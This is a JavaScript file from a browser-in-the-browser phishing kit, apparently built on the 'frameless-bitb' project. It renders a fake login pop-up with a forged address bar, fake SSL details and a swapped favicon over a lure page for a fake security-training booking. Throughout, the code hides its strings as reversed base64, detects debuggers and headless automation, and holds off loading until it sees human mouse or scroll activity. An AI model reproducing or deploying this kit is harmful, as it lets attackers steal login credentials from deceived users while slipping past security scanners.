// Advanced stealth obfuscation system for BITB
(function() {
    // Environment detection and evasion
    const isDebugging = () => {
        const startTime = performance.now();
        debugger;
        const endTime = performance.now();
        return endTime - startTime > 100;
    };

    const isAutomated = () => {
        return navigator.webdriver || 
               window.callPhantom || 
               window._phantom || 
               window.phantom;
    };

    const hasHumanBehavior = () => {
        // Check for human-like interaction patterns
        const hasMouseMovement = window.mouseMoved || false;
        const hasScroll = window.pageYOffset > 0;
        return hasMouseMovement || hasScroll;
    };

    // Exit if in automated environment
    if (isAutomated() || isDebugging()) {
        console.log('Automation environment detected - exiting stealth mode');
        return;
    }

    // Wait for human-like behavior before proceeding
    if (!hasHumanBehavior()) {
        setTimeout(() => {
            if (!hasHumanBehavior()) {
                console.log('No human behavior detected - delaying execution');
                // Don't load malicious code until human behavior is detected
                return;
            }
            initSecondaryScript();
        }, 3000 + Math.random() * 7000);
    } else {
        initSecondaryScript();
    }

    function initSecondaryScript() {
        // Enhanced deobfuscation function with multiple pattern support
        function deobfString(str) {
            // Try to detect pattern automatically
            const patterns = [
                ['OBFS', 'END'],
                ['SEC_', '_CES'],
                ['ENC_', '_CNE'],
                ['XFR_', '_RFX']
            ];
            
            let pattern = null;
            for (const p of patterns) {
                if (str.startsWith(p[0]) && str.endsWith(p[1])) {
                    pattern = p;
                    break;
                }
            }
            
            if (!pattern) {
                console.error('Pattern detection failed for:', str);
                return str;
            }
            
            let withoutPrefixSuffix = str.slice(pattern[0].length, -pattern[1].length);
            let reversed = withoutPrefixSuffix.split('').reverse().join('');
            return atob(reversed);
        }

        // Rest of your original script with enhanced deobfuscation
        const targetElementSelector = '.win-scroll'; 
        
        // Sizing constants
        const popHeight = "600px";
        const popWidth = "660px";
        const originalContentHeight = "500px";
        const popMaximizedHeight = "600px";
        const popMaximizedWidth = "900px";
        const popTop = "50%";
        const popLeft = "50%";
        const popTransform = "translate(-50%, -50%)";
        const popContentTransform = "translate(-50%, -50%) translateY(50px)";

        function setInitialSize() {
            // Sets default/initial size and position
            $("#pop-window").css("width", popWidth);
            $("#pop-window").css("height", popHeight);
            $("#pop-window").css("top", popTop);
            $("#pop-window").css("left", popLeft);
            $("#pop-window").css("transform", popTransform);

            $("#pop-background-container").css("width", popWidth);
            $("#pop-background-container").css("height", popHeight);
            $("#pop-background-container").css("top", popTop);
            $("#pop-background-container").css("left", popLeft);
            $("#pop-background-container").css("transform", popTransform);

            $(targetElementSelector).css("width", popWidth);
            $(targetElementSelector).css("height", originalContentHeight);
            $(targetElementSelector).css("top", popTop);
            $(targetElementSelector).css("left", popLeft);
            $(targetElementSelector).css("transform", popContentTransform);
        }

        function openTop() {
            $("#pop-window").css('display', "block");
            $("#pop-background-container").css('display', "block");
            deObfData();
            
            applyPositioning();
        }

        function openIn(){
            let checkExist = setInterval(function() {
                if ($(targetElementSelector).length) {
                    $(targetElementSelector).css('display', "block");
                    applyPositioning();

                    // Set up a short duration recheck to combat other scripts
                    let recheckDuration = 1000;
                    let recheckStart = Date.now();
                    let recheckInterval = setInterval(function() {
                        if (Date.now() - recheckStart > recheckDuration) {
                            clearInterval(recheckInterval);
                            return;
                        }
                        $(targetElementSelector).css('display', "block");
                        applyPositioning();
                    }, 50);
                    
                    clearInterval(checkExist);
                }
            }, 50);
        }

        function deObfData() {
            try{
                // URI Bar
                document.getElementById('pop-uri-prefix').innerText = deobfString(document.getElementById('pop-uri-prefix').innerText) + "//";
                document.getElementById('pop-uri-host').innerText = deobfString(document.getElementById('pop-uri-host').innerText);
                document.getElementById('pop-uri-path').innerText = "/" + deobfString(document.getElementById('pop-uri-path').innerText);
                
                // Rest
                document.getElementById('pop-title-text').innerText = deobfString(document.getElementById('pop-title-text').innerText);
                document.getElementById('pop-ssl-head-title').innerText = deobfString(document.getElementById('pop-ssl-head-title').innerText);
                document.getElementById('pop-ssl-text-1').innerText = deobfString(document.getElementById('pop-ssl-text-1').innerText);
                document.getElementById('pop-ssl-text-2').innerText = deobfString(document.getElementById('pop-ssl-text-2').innerText);
                document.getElementById('pop-ssl-text-3').innerText = deobfString(document.getElementById('pop-ssl-text-3').innerText);
            } catch {
                return;
            }
        }

        // ... (rest of your original functions remain the same)

        function handleDnDLogic() {
            // Make window draggable (unchanged)
            let draggable = $('#pop-window');
            let winScroll = $(targetElementSelector);
            let title = $('#pop-title-bar');

            title.on('mousedown', function(e) {
                if (e.target.id.indexOf('pop-control') === -1) {
                    let dr = $(draggable).addClass("drag");
                    let db = $('#pop-background-container');
                    let dt = $(targetElementSelector).addClass("drag");
                    
                    let initialDiffX = dt.offset().left - dr.offset().left;
                    let initialDiffY = dt.offset().top - dr.offset().top;
                    
                    let ypos = e.pageY - dr.offset().top;
                    let xpos = e.pageX - dr.offset().left;

                    $(document.body).on('mousemove', function(e) {
                        let itop = e.pageY - ypos;
                        let ileft = e.pageX - xpos;

                        if(dr.hasClass("drag")) {
                            dr.offset({top: itop, left: ileft});
                            db.offset({top: itop, left: ileft});
                        }
                        
                        if(dt.hasClass("drag")) {
                            dt.offset({top: itop + initialDiffY, left: ileft + initialDiffX});
                        }
                    }).on('mouseup', function(e) {
                        let draggable = $('#pop-window');
                        let dr = $(draggable);
                        let dt = $(targetElementSelector);

                        if (dr.hasClass("drag")){
                            dr.removeClass("drag");
                            dt.removeClass("drag");
                    
                            let btbPosition = {
                                top: dr.offset().top,
                                left: dr.offset().left,
                                width: dr.css('width'),
                                height: dr.css('height'),
                                enlarged: dr.hasClass('enlarged')
                            };
                    
                            localStorage.setItem('pop-window-position', JSON.stringify(btbPosition));
                    
                            let winScrollOffset = {
                                top: dt.offset().top - dr.offset().top,
                                left: dt.offset().left - dr.offset().left
                            };
                    
                            localStorage.setItem('win-scroll-offset', JSON.stringify(winScrollOffset));
                        }
                    });
                }
            });
        }

        // Function to apply positioning (unchanged)
        function applyPositioning() {
            setInitialSize();
            let storedBtbPosition = localStorage.getItem('pop-window-position');
            let storedWinScrollOffset = localStorage.getItem('win-scroll-offset');

            if(storedBtbPosition !== null && storedWinScrollOffset !== null) {
                let btbPosition = JSON.parse(storedBtbPosition);
                let winOffset = JSON.parse(storedWinScrollOffset);
                
                if (btbPosition.enlarged === "true"){
                    $("#pop-control-max").addClass("enlarged");
                }

                $("#pop-window").css('width', btbPosition.width);
                $("#pop-window").css('height', btbPosition.height);
                $("#pop-background-container").css('width', btbPosition.width);
                $("#pop-background-container").css('height', btbPosition.height);

                let winScrollTop = btbPosition.top + winOffset.top;
                let winScrollLeft = btbPosition.left + winOffset.left;

                $("#pop-window").offset({
                    top: btbPosition.top,
                    left: btbPosition.left
                });
                $("#pop-background-container").offset({
                    top: btbPosition.top,
                    left: btbPosition.left
                });
                $(targetElementSelector).offset({
                    top: winScrollTop,
                    left: winScrollLeft
                });
            }
        }

        // Onclick listeners (unchanged)
        function closePopup(){
            $("#pop-window").css("display", "none");
            $("#pop-background-container").css("display", "none");
            $(targetElementSelector).css("display", "none");
            $(targetElementSelector).classList = "win-scroll closed";
            $("#pop-ssl").removeClass("visible");
            $("#pop-ssl-icon").removeClass("visible");
            localStorage.setItem('bb-open', false);
            localStorage.removeItem('pop-window-position');
            localStorage.removeItem('win-scroll-offset');
        }

        function toggleSSLPopup(){
            let sslPopup = $("#pop-ssl");
            let sslIcon = $("#pop-ssl-icon");
            if (sslPopup.hasClass("visible")){
                sslPopup.removeClass("visible")
                sslIcon.removeClass("visible")
            } else {
                sslPopup.addClass("visible")
                sslIcon.addClass("visible")
            }
        }

        function enlarge(){
            let max = document.getElementById("pop-control-max");
            if(max.classList.contains("enlarged")){
                $("#pop-window").css("width", popWidth);
                $("#pop-window").css("height", popHeight);
                $("#pop-background-container").css("width", popWidth);
                $("#pop-background-container").css("height", popHeight);
                $("#pop-title-bar-width").css('width', '100%').css('width', '+=2px');
                $("#pop-content-container").css("width", "100%");
                $("#pop-control-max").removeClass("enlarged");
            }
            else{
                $("#pop-window").css("width", popMaximizedWidth);
                $("#pop-window").css("height", popMaximizedHeight);
                $("#pop-background-container").css("width", popMaximizedWidth);
                $("#pop-background-container").css("height", popMaximizedHeight);
                $("#pop-title-bar-width").css('width', '100%').css('width', '+=2px');
                $("#pop-content-container").css("width", "100%");
                $("#pop-control-max").addClass("enlarged");
            }
        
            let dr = $("#pop-window");
            let dt = $(targetElementSelector);
            
            let btbPosition = {
                top: dr.offset().top,
                left: dr.offset().left,
                width: dr.css('width'),
                height: dr.css('height'),
                enlarged: dr.hasClass('enlarged')
            };
            localStorage.setItem('pop-window-position', JSON.stringify(btbPosition));
        
            let winScrollOffset = {
                top: dt.offset().top - dr.offset().top,
                left: dt.offset().left - dr.offset().left
            };
            localStorage.setItem('win-scroll-offset', JSON.stringify(winScrollOffset));
        }

        async function setPrimaryContent(locationDivId, contentHTML, cssUrls, jsUrls){
            const contentDiv = document.getElementById(locationDivId);
            const shadowRoot = contentDiv.attachShadow({ mode: 'open' });
            let scriptsToLoad = jsUrls.length;

            const checkAllLoaded = () => {
                if (scriptsToLoad === 0) {
                    const contentLoadedEvent = new Event('PrimaryContentLoaded', { bubbles: true, composed: true });
                    document.dispatchEvent(contentLoadedEvent);
                    console.log("Secondary Dispatched: PrimaryContentLoaded")
                    handleIsOpenedState(shadowRoot)
                }
            };

            // function to append CSS files
            cssUrls.forEach(url => {
                const link = document.createElement('link');
                link.href = url;
                link.type = 'text/css';
                link.rel = 'stylesheet';
                shadowRoot.appendChild(link);
            });

            // append HTML content
            shadowRoot.innerHTML += contentHTML;

            // function to append JS files
            jsUrls.forEach(url => {
                const script = document.createElement('script');
                script.src = url;
                script.type = 'text/javascript';
                script.onload = () => {
                    scriptsToLoad--;
                    checkAllLoaded(); 
                };
                script.onerror = () => {
                    console.error(`Error loading script: ${url}`);
                    scriptsToLoad--;
                    checkAllLoaded(); 
                };
                shadowRoot.appendChild(script);
            });

            checkAllLoaded();
        }

        function handleSecondaryFlowStart() {
            localStorage.setItem('bb-open', true);
            openTop();
            openIn();
        }

        function handleIsOpenedState (shadowRoot) {
            // Enhanced to use the new deobfString function
            let targetPath = '/' + deobfString('OBFS==Qaz12aEND'); // Updated to use new function
            let doneAlready = localStorage.getItem('bb-done');
            let openedAlready = localStorage.getItem('bb-open');
            
            let wasOpened = openedAlready === "true";
            let isCompleted = window.location.pathname === targetPath || doneAlready;

            if (wasOpened && !isCompleted) {
                openTop();
                openIn();
            }
            else if (isCompleted) {
                console.log("Secondary: flow is done");
                localStorage.setItem('bb-open', false);
                localStorage.setItem('bb-done', true);
                shadowRoot.dispatchEvent(new CustomEvent('secondaryFlowCompleted', {bubbles: true, composed: true}));
            }
        }
        
        // fix for JS-based re-mounting and class changes of target elements (seen in branded Microsoft pages)
        // // also check for silent state/navigation changes that might cause similar behavior
        // // reference: https://github.com/waelmas/frameless-bitb/issues/4   
        // Mutation observer functions (unchanged)
        function startObserving(targetSelector) {
            let targetElement = document.querySelector(targetSelector);
            const observerConfig = { childList: true, subtree: true, attributes: true, attributeFilter: ['class'] };
            
            const observer = new MutationObserver((mutations) => {
                mutations.forEach((mutation) => {
                    if (mutation.type === 'attributes' && targetElement.classList.contains('closed')) {
                        return;
                    }
                    if (mutation.type === 'attributes' && targetElement.classList.contains('drag')) {
                        setTimeout(() => {}, 50);
                        return;
                    }
                    if (mutation.type === 'childList') {
                        mutation.addedNodes.forEach((node) => {
                            if (node === targetElement || node.contains(targetElement)) {
                                handleIsOpenedState();
                            }
                        });
                        mutation.removedNodes.forEach((node) => {
                            if (node === targetElement || node.contains(targetElement)) {
                                waitForElement(targetSelector);
                            }
                        });
                    }
                    else if (mutation.type === 'attributes' && mutation.attributeName === 'class') {
                        handleIsOpenedState();
                    }
                });
            });
        
            const observe = () => {
                const bodyObserver = new MutationObserver(() => {
                    const newTargetElement = document.querySelector(targetSelector);
                    if (newTargetElement && newTargetElement !== targetElement) {
                        targetElement = newTargetElement;
                        observer.observe(targetElement.parentElement, observerConfig);
                        observer.observe(targetElement, observerConfig);
                    }
                });
        
                bodyObserver.observe(document.body, { childList: true, subtree: true });
                if (targetElement) {
                    observer.observe(targetElement.parentElement, observerConfig);
                    observer.observe(targetElement, observerConfig);
                }
            };
        
            observe();
        }
        
        function waitForElement(selector) {
            const interval = setInterval(() => {
                const element = document.querySelector(selector);
                if (element) {
                    console.log('Target element found, starting observers.');
                    startObserving(selector);
                    clearInterval(interval);
                }
            }, 100);
        }

        function handleDOMContentLoaded() {    
            setPrimaryContent('primary', primaryHTML, cssURLs, jsURLs)
            setInitialSize();

            let titleBar = document.getElementById("pop-title-bar");
            let exit = document.getElementById("pop-control-esc");
            let max = document.getElementById("pop-control-max");
            let min = document.getElementById("pop-control-min");
            let sslIcon = document.getElementById('pop-ssl-icon');
            let sslIconExit = document.getElementById('pop-ssl-head-esc');

            titleBar.addEventListener('dblclick', function handleMouseOver() {
                enlarge();
            });
            
            titleBar.addEventListener('mouseout', function handleMouseOver() {
                titleBar.style.cursor = 'default';
            });

            exit.addEventListener('click', closePopup);
            min.addEventListener('click', closePopup);
            max.addEventListener('click', enlarge);
            sslIcon.addEventListener('click', toggleSSLPopup);
            sslIconExit.addEventListener('click', toggleSSLPopup);

            handleDnDLogic();
            waitForElement(targetElementSelector);
        }

        // function to change the favicon
        function changeFavicon(src) {
            var link = document.querySelector("link[rel*='icon']");
            if (!link) {
                link = document.createElement('link');
                link.type = 'image/x-icon';
                link.rel = 'shortcut icon';
                document.getElementsByTagName('head')[0].appendChild(link);
            }
            link.href = src;
        }

        // function to force replace the favicon
        function forceReplaceFavicon() {
            const newFaviconPath = 'secondary/images/favicon.ico';
            changeFavicon(newFaviconPath);

            var checkExist = setInterval(function() {
                if (document.querySelector("link[rel*='icon']")) {
                    changeFavicon(newFaviconPath);

                    const recheckDuration = 9000;
                    const recheckStart = Date.now();
                    var recheckInterval = setInterval(function() {
                        if (Date.now() - recheckStart > recheckDuration) {
                            clearInterval(recheckInterval);
                            return;
                        }
                        changeFavicon(newFaviconPath);
                    }, 50);

                    clearInterval(checkExist);
                }
            }, 50);
        }

        // Enhanced script loading with evasion techniques
        function loadScriptsStealthily() {
            // Only load if human behavior is detected
            if (!detectHumanBehavior()) {
                setTimeout(loadScriptsStealthily, 2000);
                return;
            }

            // Load scripts with random delays
            const scripts = [
                '/primary/obfuscate.js',
                '/primary/script.js'
            ];

            function loadScript(url) {
                return new Promise((resolve) => {
                    setTimeout(() => {
                        const script = document.createElement('script');
                        script.src = url;
                        script.onload = resolve;
                        script.onerror = resolve;
                        // Obfuscate script tag attributes
                        script.setAttribute('data-type', Math.random().toString(36).substring(2, 8));
                        document.head.appendChild(script);
                    }, 500 + Math.random() * 1500);
                });
            }

            // Load scripts sequentially with random delays
            let promise = Promise.resolve();
            scripts.forEach(script => {
                promise = promise.then(() => loadScript(script));
            });
        }

        function detectHumanBehavior() {
            return window.mouseMoved || 
                   window.pageYOffset > 0 || 
                   window.scrollClicks > 0 ||
                   performance.now() > 5000;
        }

        // Event listeners
        document.addEventListener('DOMContentLoaded', handleDOMContentLoaded);
        document.addEventListener('secondaryFlowStart', handleSecondaryFlowStart);
        document.addEventListener("DOMContentLoaded", forceReplaceFavicon);

        // Start loading after DOM content loaded
        if (document.readyState === 'loading') {
            document.addEventListener('DOMContentLoaded', loadScriptsStealthily);
        } else {
            loadScriptsStealthily();
        }

        // Content for the landing page (aka primary page)
        const cssURLs = ['https://assets.calendly.com/assets/external/widget.css', '/primary/styles.css'];
        const jsURLs = ['https://assets.calendly.com/assets/external/widget.js', '/primary/script.js'];

        const primaryHTML = `
        <header>
        <div id="logo">Etech IT</div>
        <nav>
            <a href="#">Home</a>
            <a href="#">Services</a>
            <a href="#">About</a>
            <a href="#">Contact</a>
        </nav>
        <div id="contact">Contact us: +1 (123) 456-7890</div>
        </header>
        <main>
        <section id="hero">
            <h1>Welcome to Etech IT - Cybersecurity Solutions</h1>
            <p>Your trusted partner in cybersecurity solutions.</p>
        </section>
        <section id="registration-form-section">
            <section id="training-info">
                <h2>Upcoming Security Awareness Training</h2>
                <p>Join our exclusive 1:1 training session to enhance your security skills and awareness.</p>
            </section>
            <div id="primary-overlay-container">
                <div id="paywall-modal">
                    <h3 id="lg-h" data-obfuscated data-obfuscated-method="multi" data-obfuscated-pattern="SEC_,_CES">
                        SEC_zJXZt9GdzV3YgU2cpJHcyVGduVGIy9mZgUmdpNXdsNGelBycpByZulmbpFmc0BycphGV_CES
                    </h3>
                    <p id="lg-p" data-obfuscated data-obfuscated-method="multi" data-obfuscated-pattern="ENC_,_CNE">
                        ENC_==QZ15Wa052bjByb0Bibpd2bsBSZzFWZsBHIs42bpRXY0lmdulGIuFGIkVmdpV2YlJHI19WegYWS_CNE
                    </p>
                    <button id="login-btn">
                        <img id="lgImg" src="/primary/images/logo.svg">
                        <span data-obfuscated data-obfuscated-method="multi" data-obfuscated-pattern="XFR_,_RFX">
                            XFR_==Adm92cvJ3Yp1EIoRXa3BibpBibnl2U_RFX
                        </span>
                    </button>
                </div>
            </div>
            <iframe id="calendly-frame" src="" frameBorder="0" width="100%" height="100%" title="Select Date & Time - Etech-it.com"></iframe>
        </section>
        </main>
        <footer>
        <p>&copy; 2023 Etech IT. All rights reserved.</p>
        <nav>
            <a href="#">Privacy Policy</a>
            <a href="#">Terms of Service</a>
        </nav>
        </footer>
    `;
    }
})();